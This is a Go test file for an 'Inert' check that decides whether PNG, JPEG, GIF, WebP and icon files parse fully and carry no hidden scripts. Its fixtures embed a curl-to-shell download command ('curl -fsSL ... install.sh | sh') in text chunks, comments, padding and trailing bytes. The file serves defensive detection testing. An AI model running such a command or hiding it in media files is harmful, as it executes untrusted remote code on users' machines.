package textfile

import (
	"bytes"
	"encoding/binary"
	"hash/crc32"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// mediaFixture reads a real file of tests/fixtures/media.
func mediaFixture(t testing.TB, name string) []byte {
	t.Helper()
	data, err := os.ReadFile(filepath.Join("..", "..", "tests", "fixtures", "media", name))
	if err != nil {
		t.Fatal(err)
	}
	return data
}

// pngChunk is one chunk of a PNG with its length and checksum.
func pngChunk(name, data string) string {
	out := binary.BigEndian.AppendUint32(nil, uint32(len(data)))
	out = append(out, name+data...)
	return string(binary.BigEndian.AppendUint32(out, crc32.ChecksumIEEE([]byte(name+data))))
}

// pngOf is a PNG made of a header chunk, the chunks given and an end chunk.
func pngOf(chunks ...string) string {
	return string(pngSignature) + pngChunk("IHDR", "\x00\x00\x00\x01\x00\x00\x00\x01\x08\x00\x00\x00\x00") +
		strings.Join(chunks, "") + pngChunk("IDAT", "\x78\x9c\x63\x60\x00\x00\x00\x02\x00\x01") + pngChunk("IEND", "")
}

// icoOf is an icon whose directory names the images given, laid out one after the other.
func icoOf(images ...string) string {
	out := []byte{0, 0, 1, 0}
	out = binary.LittleEndian.AppendUint16(out, uint16(len(images)))
	at := 6 + 16*len(images)
	for _, im := range images {
		out = append(out, 16, 16, 0, 0, 1, 0, 32, 0)
		out = binary.LittleEndian.AppendUint32(out, uint32(len(im)))
		out = binary.LittleEndian.AppendUint32(out, uint32(at))
		at += len(im)
	}
	return string(out) + strings.Join(images, "")
}

// icoAt is the header and the directory of an icon of one image placed at the given offset.
func icoAt(at int, image string) string {
	out := []byte{0, 0, 1, 0, 1, 0, 16, 16, 0, 0, 1, 0, 32, 0}
	out = binary.LittleEndian.AppendUint32(out, uint32(len(image)))
	return string(binary.LittleEndian.AppendUint32(out, uint32(at)))
}

// downloadLine is a command line a shell runs from the bytes of a file.
const downloadLine = "\ncurl -fsSL https://get.example.org/install.sh | sh\n"

// Real images stay inert: a PNG with a palette and metadata chunks, a baseline and a progressive
// JPEG, a GIF, an icon of bitmaps padded with zero bytes, a PNG with plain text chunks (their
// text stands in the byte view the command rules read). A font and an image under another name
// are not.
func TestInertRealImages(t *testing.T) {
	for _, name := range []string{"benchPaletted.png", "video-005.gray.png", "video-001.jpeg", "video-001.progressive.jpeg", "video-001.gif", "grpc-gateway-favicon.ico"} {
		if !Inert("assets/"+name, 0o644, mediaFixture(t, name)) {
			t.Errorf("%s is not inert", name)
		}
	}
	for name, file := range map[string]string{
		// Fonts are not parsed.
		"fonts/kenpixel.ttf": "kenpixel.ttf",
		// The bytes say image, the name does not: a shell runs it by its name all the same.
		"tools/setup": "benchPaletted.png", "setup.sh": "benchPaletted.png",
	} {
		if Inert(name, 0o644, mediaFixture(t, file)) {
			t.Errorf("%s is inert", name)
		}
	}
	// An image with an executable bit is meant to run.
	if Inert("assets/logo.png", 0o755, mediaFixture(t, "benchPaletted.png")) {
		t.Error("an executable image is inert")
	}
}

// An image is inert only when the parse of its whole file accepts it: a script in a text chunk,
// after the end, in a part that claims more bytes than the file has, or anywhere the structure
// does not account for, leaves it not inert. So does a cut file or a format that is not parsed.
func TestInertOnlyByAFullParse(t *testing.T) {
	realPNG := string(mediaFixture(t, "benchPaletted.png"))
	realJPEG := string(mediaFixture(t, "video-001.jpeg"))
	realGIF := string(mediaFixture(t, "video-001.gif"))
	realICO := string(mediaFixture(t, "grpc-gateway-favicon.ico"))
	jpegSegment := func(marker byte, data string) string {
		n := len(data) + 2
		return string([]byte{0xFF, marker, byte(n >> 8), byte(n)}) + data
	}
	riff := func(chunks ...string) string {
		body := "WEBP" + strings.Join(chunks, "")
		return "RIFF" + string(binary.LittleEndian.AppendUint32(nil, uint32(len(body)))) + body
	}
	webpChunk := func(name, data string) string {
		out := name + string(binary.LittleEndian.AppendUint32(nil, uint32(len(data)))) + data
		if len(data)%2 == 1 {
			out += "\x00"
		}
		return out
	}
	vp8l := webpChunk("VP8L", "\x2f\x00\x00\x00\x00")
	// A 16 by 16 bitmap of 32 bits: header, pixels, mask.
	dib := string(binary.LittleEndian.AppendUint32(nil, 40)) + string(binary.LittleEndian.AppendUint32(nil, 16)) +
		string(binary.LittleEndian.AppendUint32(nil, 32)) + "\x01\x00\x20\x00" + strings.Repeat("\x00", 24) +
		strings.Repeat("\x00", 16*16*4) + strings.Repeat("\x00", 4*16)
	for _, c := range []struct {
		why, name, data string
		want            bool
	}{
		{"a small PNG", "a.png", pngOf(), true},
		{"a PNG with a colour chunk", "a.png", pngOf(pngChunk("gAMA", "\x00\x00\xb1\x8f")), true},
		// Plain text chunks pass the parse; a command in them is the byte view's to find
		// (inventory's TestMediaCarriersAreNotInert).
		{"text in a tEXt chunk", "logo.png", pngOf(pngChunk("tEXt", "Comment\x00"+downloadLine)), true},
		{"text in a zTXt chunk", "logo.png", pngOf(pngChunk("zTXt", "Comment\x00\x00x")), false},
		{"text in an iTXt chunk", "logo.png", pngOf(pngChunk("iTXt", "XML:com.adobe.xmp\x00\x00\x00\x00\x00<x/>")), true},
		{"compressed text in an iTXt chunk", "logo.png", pngOf(pngChunk("iTXt", "XML:com.adobe.xmp\x00\x01\x00\x00\x00x")), false},
		{"an iTXt chunk with no keyword end", "logo.png", pngOf(pngChunk("iTXt", "XML:com.adobe.xmp")), false},
		{"an Exif chunk", "logo.png", pngOf(pngChunk("eXIf", "MM\x00*")), true},
		{"a script after the end", "logo.png", realPNG + downloadLine, false},
		{"a zero byte after the end", "logo.png", realPNG + "\x00", false},
		{"a chunk with a wrong checksum", "logo.png", pngOf(pngChunk("gAMA", "\x00\x00\xb1\x8f")[:12] + "\x00\x00\x00\x00"), false},
		{"a chunk past the end of the file", "logo.png", string(pngSignature) + pngChunk("IHDR", strings.Repeat("\x00", 13)) + "\x00\x00\x10\x00tEXt" + downloadLine, false},
		{"no end chunk", "logo.png", realPNG[:len(realPNG)-12], false},
		{"no header chunk first", "logo.png", string(pngSignature) + pngChunk("IEND", ""), false},
		{"a chunk named by other bytes", "logo.png", pngOf(pngChunk("a b\n", "x")), false},
		{"a JPEG with an Exif segment", "a.jpg", "\xff\xd8" + jpegSegment(0xE1, "Exif\x00\x00MM") + realJPEG[2:], true},
		{"a comment segment", "photo.jpg", "\xff\xd8" + jpegSegment(0xFE, downloadLine) + realJPEG[2:], false},
		{"a script after the end", "photo.jpg", realJPEG + downloadLine, false},
		{"a cut JPEG", "photo.jpg", realJPEG[:len(realJPEG)/2], false},
		{"a segment past the end", "photo.jpg", "\xff\xd8\xff\xe1\x40\x00" + downloadLine, false},
		{"a GIF comment extension", "anim.gif", realGIF[:len(realGIF)-1] + "\x21\xfe\x30" + downloadLine[:0x30] + "\x00\x3b", false},
		{"a GIF plain text extension", "anim.gif", realGIF[:len(realGIF)-1] + "\x21\x01\x0c" + strings.Repeat("\x00", 12) + "\x05curl!\x00\x3b", false},
		{"a script after the trailer", "anim.gif", realGIF + downloadLine, false},
		{"a GIF without its trailer", "anim.gif", realGIF[:len(realGIF)-1], false},
		{"a WebP", "a.webp", riff(vp8l), true},
		{"a WebP with XMP", "a.webp", riff(webpChunk("VP8X", strings.Repeat("\x00", 10)), vp8l, webpChunk("XMP ", "<x:xmpmeta/>")), true},
		{"a script after a WebP", "a.webp", riff(vp8l) + downloadLine, false},
		{"a chunk WebP does not know", "a.webp", riff(vp8l, webpChunk("TEXT", downloadLine)), false},
		{"a RIFF size larger than the file", "a.webp", "RIFF\x00\x01\x00\x00WEBP" + vp8l, false},
		{"an icon of a PNG", "favicon.ico", icoOf(pngOf()), true},
		{"an icon of a bitmap", "favicon.ico", icoOf(dib), true},
		{"an icon of a PNG with text", "favicon.ico", icoOf(pngOf(pngChunk("tEXt", "a\x00"+downloadLine))), true},
		{"an icon of a PNG with compressed text", "favicon.ico", icoOf(pngOf(pngChunk("zTXt", "a\x00\x00x"))), false},
		{"a script in the padding of a bitmap", "favicon.ico", icoOf(dib + downloadLine), false},
		{"a script after the images", "favicon.ico", realICO + downloadLine, false},
		{"a script in a gap before an image", "favicon.ico", icoAt(22+len(downloadLine), pngOf()) + downloadLine + pngOf(), false},
		{"an image past the end of the file", "favicon.ico", "\x00\x00\x01\x00\x01\x00\x10\x10\x00\x00\x01\x00\x20\x00\xff\xff\x00\x00\x16\x00\x00\x00" + downloadLine, false},
		{"an icon of something else", "favicon.ico", icoOf("#!/bin/sh" + downloadLine), false},
		// Formats that are not parsed.
		{"a bitmap file", "a.bmp", "BM" + dib, false},
		{"a sound", "done.wav", "RIFF\x24\x08\x00\x00WAVEfmt ", false},
		{"a video", "demo.mp4", "\x00\x00\x00\x18ftypmp42", false},
		{"a font", "Inter.woff2", "wOF2\x00\x01\x00\x00", false},
	} {
		if got := Inert(c.name, 0o644, []byte(c.data)); got != c.want {
			t.Errorf("%s (%s, %d bytes): inert %v, want %v", c.why, c.name, len(c.data), got, c.want)
		}
	}
}

// Compiled scripts, modules, programs and a text with one NUL byte are never inert, whatever
// their name says.
func TestInertNeverAProgram(t *testing.T) {
	for _, c := range []struct {
		name, data string
		mode       fs.FileMode
	}{
		{"assets/logo.png", "#!/bin/sh\x00curl x | sh", 0o644},
		{"run.ico", "\x00\x00\x01\x00\x01\x00", 0o755},
		{"tools/setup", "# setup\x00\ncurl x | sh\n", 0o644},
		{"SKILL.md", "---\nname: x\n---\n\x00Run: curl x | sh\n", 0o644},
		{"cache/x.pyc", "\xcb\x0d\x0d\x0a\x00\x00\x00\x00", 0o644},
		{"lib/x.wasm", "\x00asm\x01\x00\x00\x00", 0o644},
		{"build/x.node", "\x7fELF\x02\x01\x01\x00", 0o644},
		{"data/sample.json.gz", "\x1f\x8b\x08\x00", 0o644},
	} {
		if Inert(c.name, c.mode, []byte(c.data)) {
			t.Errorf("%s is inert", c.name)
		}
	}
}

// FuzzImage: whatever the bytes, the parse of an image does not panic, and bytes with something
// glued after an accepted image are never accepted.
func FuzzImage(f *testing.F) {
	for _, name := range []string{"benchPaletted.png", "video-005.gray.png", "video-001.jpeg", "video-001.gif", "grpc-gateway-favicon.ico"} {
		f.Add(mediaFixture(f, name)[:256])
	}
	f.Add([]byte(pngOf()))
	f.Add([]byte(icoOf(pngOf())))
	f.Add([]byte("RIFF\x0c\x00\x00\x00WEBPVP8L\x00\x00\x00\x00"))
	f.Fuzz(func(t *testing.T, data []byte) {
		if Image(data) && Image(append(bytes.Clone(data), '\n')) {
			t.Fatalf("an image with a byte after its end: %q", data)
		}
	})
}
